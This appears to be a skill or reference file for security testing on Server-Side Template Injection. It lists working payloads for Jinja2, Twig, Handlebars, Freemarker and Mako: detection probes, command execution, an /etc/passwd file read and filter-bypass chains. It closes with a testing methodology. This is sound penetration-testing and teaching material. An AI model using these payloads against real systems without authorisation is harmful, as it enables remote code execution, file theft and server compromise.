---
name: template_injection
description: Server-Side Template Injection (SSTI) attacks across Jinja2, Twig, Freemarker, Handlebars, and other template engines
---

# Template Injection

Server-Side Template Injection (SSTI) occurs when user input is included in a template string that is processed by a template engine. This can lead to Remote Code Execution (RCE), file access, and full server compromise.

## Attack Surface

**Common Template Engines**
- **Python**: Jinja2, Mako, Tornado, Django Templates
- **PHP**: Twig, Blade, Smarty, PHP native
- **Node.js**: Handlebars, EJS, Pug, Nunjucks, Mustache
- **Java**: Freemarker, Velocity, Thymeleaf
- **Ruby**: ERB, Slim, Haml

**Injection Points**
- User input in template strings: `render_template_string(f"Hello {name}")`
- Custom error pages with user input
- Email templates with user-controlled content
- Report/document generators
- CMS content fields

## Key Vulnerabilities

### Jinja2 (Python)

**Basic Detection**
```
{{7*7}}
```
If the response contains `49`, the template is vulnerable.

**RCE via MRO**
```python
{{''.__class__.__mro__[1].__subclasses__()}}
```

**RCE via OS Command**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**File Read**
```python
{{config.__class__.__init__.__globals__['open']('/etc/passwd').read()}}
```

### Twig (PHP)

**Basic Detection**
```
{{7*7}}
```

**RCE**
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

### Handlebars (Node.js)

**Basic Detection**
```
{{7*7}}
```

**RCE via Prototype**
```
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub_type "constructor")}}
      {{this.pop}}
      {{#with string.split as |clobberlist|}}
        {{#each (list "require('child_process').execSync('id')")}}
          {{this}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Freemarker (Java)

**Basic Detection**
```
${7*7}
```

**RCE via Execute**
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### Mako (Python)

**Basic Detection**
```
<% x = 7 * 7 %>${x}
```

**RCE**
```
<% import os %> ${os.popen('id').read()}
```

## Detection Techniques

**String Interpolation**
```
{{7*7}} → 49
${7*7} → 49
<%= 7*7 %> → 49
#{7*7} → 49
```

**Math Operations**
```
{{7*'7'}} → 49
{{7+7}} → 14
{{7-7}} → 0
```

**String Operations**
```
{{"abc"+"def"}} → abcdef
{{"abc".length}} → 3
```

## Bypass Techniques

**Char Avoidance**
```python
{{().__class__.__bases__[0].__subclasses__()}}
```

**String Concatenation**
```python
{{config['__cla'+'ss__']['__ini'+'t__']['__glo'+'bals__']}}
```

**Unicode Bypass**
```python
{{config['__cla\u0073s__']}}
```

**Attribute Access**
```python
{{config|attr('__class__')}}
```

**Filter Bypass**
```python
{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os').popen('id').read()}}
```

## Testing Methodology

1. **Detect template engine** — inject math operations (`{{7*7}}`, `${7*7}`)
2. **Identify engine type** — test different syntaxes (Jinja2, Twig, Handlebars)
3. **Map available classes** — enumerate subclasses and accessible objects
4. **Test for RCE** — attempt OS command execution
5. **Test for file access** — attempt to read/write files
6. **Test for SSRF** — attempt to make network requests
7. **Chain for impact** — combine with information disclosure or code execution

## Validation

1. Demonstrate template expression evaluation (math operations)
2. Show code execution via template injection
3. Prove file read/write access
4. Demonstrate SSRF from template injection

## False Positives

- User input is not included in template strings
- Template engine auto-escapes all user input
- Input validation prevents special characters
- Template sandboxing prevents code execution
- Web Application Firewall (WAF) blocks template injection payloads

## Impact

- Remote Code Execution (RCE)
- File read/write access
- Server compromise
- Data exfiltration
- Lateral movement

## Pro Tips

1. Always start with math operations to detect template injection
2. Identify the template engine before attempting exploitation
3. Check for sandbox restrictions — some engines sandbox code execution
4. Test for blind template injection (timing-based or boolean-based)
5. Check for template files that may be writable
6. Test email templates and report generators — they often have SSTI

## Summary

SSTI is one of the most critical vulnerabilities, leading directly to RCE. Focus on detecting the template engine, mapping available classes, and escalating to code execution. The key is identifying that user input is included in a template string processed server-side.
